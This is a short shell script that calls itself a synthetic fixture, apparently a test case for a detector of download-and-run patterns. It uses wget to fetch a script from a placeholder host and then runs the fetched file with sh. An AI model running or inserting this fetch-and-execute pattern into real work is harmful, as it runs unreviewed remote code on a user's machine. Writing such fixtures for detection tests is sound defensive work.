#!/bin/sh
# Synthetic fixture: explicit-output wget download, then the same file run with sh (the G25 shape, not G29).
wget -O b.sh https://example.invalid/a.sh
sh b.sh
